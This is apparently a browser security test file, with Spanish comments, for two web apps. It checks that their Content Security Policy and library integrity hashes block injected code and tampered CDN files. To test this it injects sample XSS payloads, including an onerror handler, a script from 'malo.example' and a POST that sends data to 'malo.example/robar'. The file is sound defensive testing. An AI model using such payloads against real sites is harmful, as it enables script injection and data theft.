// Protecciones de las dos apps: la CSP bloquea código inyectado y la huella de las librerías rechaza
// un archivo de la CDN alterado. No necesita internet. Uso: node tests/seguridad.mjs
import { servir, abrir, violacionesCSP } from './comun.mjs';
const srv = await servir(8130), b = await abrir();
let fallos = 0;
const ok = (n, c, d = '') => { if (!c) fallos++; console.log(`${c ? 'OK   ' : 'FALLA'} ${n}${d !== '' ? ' | ' + d : ''}`); };

// La CDN "comprometida": cualquier archivo de código vuelve con otro contenido.
const alterada = route => route.fulfill({ status: 200, body: 'window.__alterada = true; self.__alterada = true;', headers: { 'content-type': 'text/javascript', 'access-control-allow-origin': '*' } });

for (const [app, url, cargar] of [
  ['Escáner Libre', 'http://127.0.0.1:8130/', [
    ['pdf-lib (script con integridad)', () => import('./js/libs.js').then(L => L.getPDFLib())],
    ['pdf.js (módulo revisado por el service worker)', () => import('./js/libs.js').then(L => L.getPdfjs())],
    ['Tesseract (script con integridad)', () => import('./js/libs.js').then(L => L.getTesseract())],
  ]],
  ['Cronograma', 'http://127.0.0.1:8130/planificador/', [
    ['pdf.js (módulo revisado por el service worker)', () => import('./js/pdf.js').then(P => P.itemsDePDF(new File(['%PDF-1.4'], 'x.pdf')))],
    ['Tesseract (script con integridad)', () => import('./js/foto.js').then(F => F.itemsDeFoto(Object.assign(document.createElement('canvas'), { width: 20, height: 20 })))],
  ]],
]) {
  const ctx = await b.newContext();
  await ctx.route('https://cdn.jsdelivr.net/**', alterada);
  const p = await ctx.newPage();
  await p.goto(url); await p.evaluate(() => navigator.serviceWorker.ready); await p.reload(); await p.waitForTimeout(500);

  // 1) Código inyectado en la página (como si una copia o un nombre trajeran HTML).
  const antes = violacionesCSP.length;
  const r = await p.evaluate(async () => {
    const vio = [];
    addEventListener('securitypolicyviolation', e => vio.push(e.effectiveDirective));
    document.body.insertAdjacentHTML('beforeend', '<img src="data:," onerror="window.__inyectado=1"><img src="https://malo.example/robar?d=1">');
    const s = document.createElement('script'); s.src = 'https://malo.example/x.js'; document.head.append(s);
    // (eval no se puede probar desde aquí: el código de la prueba tiene permiso especial del navegador)
    const scriptSrc = (document.querySelector('meta[http-equiv=Content-Security-Policy]')?.content.match(/script-src([^;]*)/) || [])[1] || '';
    const evalBloqueado = !!scriptSrc && !/unsafe-eval|unsafe-inline|\*/.test(scriptSrc);
    let envio = 'enviado'; try { await fetch('https://malo.example/robar', { method: 'POST', body: 'datos' }); } catch { envio = 'bloqueado'; }
    await new Promise(r => setTimeout(r, 300));
    return { inyectado: !!window.__inyectado, evalBloqueado, envio, vio };
  });
  violacionesCSP.splice(antes); // estas sí se esperaban
  ok(`${app}: no corre código inyectado en el HTML`, !r.inyectado);
  ok(`${app}: no carga scripts de otros sitios`, r.vio.includes('script-src-elem'), r.vio.join(', '));
  ok(`${app}: no envía datos a otros sitios`, r.envio === 'bloqueado' && r.vio.includes('connect-src') && r.vio.includes('img-src'));
  ok(`${app}: ni eval ni scripts dentro del HTML permitidos`, r.evalBloqueado);

  // 2) Librerías alteradas en la CDN: no deben ejecutarse.
  for (const [n, fn] of cargar) {
    const res = await p.evaluate(fn).then(() => 'cargó', e => 'rechazada: ' + String(e.message || e).slice(0, 80));
    const corrio = await p.evaluate(() => !!window.__alterada);
    ok(`${app}: ${n} alterada no se ejecuta`, res.startsWith('rechazada') && !corrio, res);
  }
  violacionesCSP.splice(antes);
  await ctx.close();
}
await b.close(); srv.close();
console.log(fallos ? `\n${fallos} prueba(s) fallaron` : '\nTODO BIEN');
process.exit(fallos ? 1 : 0);
